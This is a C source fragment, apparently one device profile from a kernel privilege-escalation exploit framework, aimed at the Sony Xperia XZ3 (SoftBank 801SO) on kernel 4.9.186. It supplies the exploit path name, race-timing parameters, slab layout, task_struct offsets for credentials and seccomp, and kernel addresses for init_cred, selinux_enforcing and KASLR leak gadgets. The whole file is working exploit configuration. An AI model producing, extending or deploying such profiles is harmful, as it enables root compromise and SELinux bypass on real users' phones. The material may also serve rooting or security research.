/*
 * Sony Xperia XZ3 (SoftBank 801SO / akatsuki-sbm)
 * kernel 4.9.186-perf+ / build 52.1.D.0.382
 *
 * 4.9 branch port (configfs-mm-reclaim-v1 + pgd-hijack KASLR leak).
 * See xz3/FINDINGS.md for the static analysis behind every value.
 */
    {
        .profile_version = 6u,
        .target = "akatsuki-sbm-52.1.D.0.382",
        .match = {
            .product = "801SO",
            .model = "*",
            .fingerprint = "Sony/801SO/801SO:10/52.1.D.0.382/052001D000038200726438165:user/release-keys",
            .incremental = "052001D000038200726438165",
            .kernel_release = "4.9.186-perf+",
            .machine = "aarch64",
            .arch = "arm64",
        },
        .exploit = {
            .path = "configfs-mm-reclaim-v1",
            .waiter_core = 2u,
            .consumer_core = 3u,
            .consumer_delay_us = 15000u,
            .thumb = 0u,
            /* sizeof(mm_struct)=0x350, SLAB_HWCACHE_ALIGN -> 0x380 object,
             * SLUB min_objects=4*(fls(8)+1)=20 -> order 3 (32KB), 36 objects */
            .mm_objs = 36u,
            .mm_slab_shift = 15u,
            .kaslr = 1u,
            .dmap_leak = 1u,
            /* Verified on 801SO / 4.9.186-perf+: 32-bit compat IPv4 TCP
             * setsockopt path, waiter at stack offset 8, fake lock owner=0. */
            .stamp_method = 2u,
            .stamp_offset = 8u,
            .lock_no_owner = 1u,
        },
        .layout = {
            .task_tasks_off = 0x00000578u,
            .task_real_cred_off = 0x00000830u,
            .task_cred_off = 0x00000838u,
            .task_comm_off = 0x00000840u,
            .task_pid_off = 0x00000678u,
            .task_prio_off = 0x000000a0u,
            .task_usage_off = 0x00000060u,
            .task_seccomp_off = 0x000008d8u,
            .task_pi_zero_off = 0x00000900u,
            .task_pi_zero_end_off = 0x00000918u,
            .task_pi_blocked_off = 0x00000910u,
            .mm_obj_size = 0x00000380u,
        },
        .addr = {
            .init_task = 0xffffff800a221900ull,
            .pi_task = 0xffffff800a221900ull,
            /* struct cred init_cred (kernel/cred.c), link-time address */
            .init_cred = 0xffffff800a22fcd0ull,
            .ashmem_fops = 0xffffff80093311f8ull,
            /* &ashmem_misc.fops (miscdevice + 0x10) */
            .ashmem_misc_fops = 0xffffff800a337238ull,
            .ashmem_open = 0xffffff8008b52678ull,
            .ashmem_release = 0xffffff8008b52518ull,
            .ashmem_ioctl = 0xffffff8008b52d00ull,
            .ashmem_mmap = 0xffffff8008b526fcull,
            .configfs_read_file = 0xffffff8008280854ull,
            .configfs_write_file = 0xffffff8008280c54ull,
            .selinux_enforcing = 0xffffff800a491000ull,
            .kernel_image_base = 0xffffff8008080000ull,
            /* direct-map geometry: PAGE_OFFSET, DRAM base, physical _text */
            .page_offset = 0xffffffc000000000ull,
            .phys_offset = 0x0000000080000000ull,
            .phys_load = 0x0000000080080000ull,
            /* boot_id leak gadgets:
             *   leak_value = &ashmem_fops.unlocked_ioctl slot
             *   leak_sink  = &random_table[boot_id].data
             *   anchor     = link address stored in that slot */
            .leak_text_anchor = 0xffffff8008b52d00ull,
            .leak_value = 0xffffff8009331240ull,
            .leak_sink = 0xffffff800a2b19f0ull,
        },
        .analysis = {
            .ota_sha256 = "",
            .boot_sha256 = "5b7411e543bd3ffac87acca855020d9009ad5293876d25cbbc34ea0f5d67ed50",
            .kernel_sha256 = "0e86440ddc4adcd952ba344521a50f62cf8db943a588df107eaf5763b7604681",
            .kernel_config_sha256 = "",
            .second_sha256 = "",
            .critical_anchors_sha256 = "",
            .reference = "self",
            .kernel_size = 0x02000000u,
            .kernel_similarity_ppm = 1000000u,
        },
    },
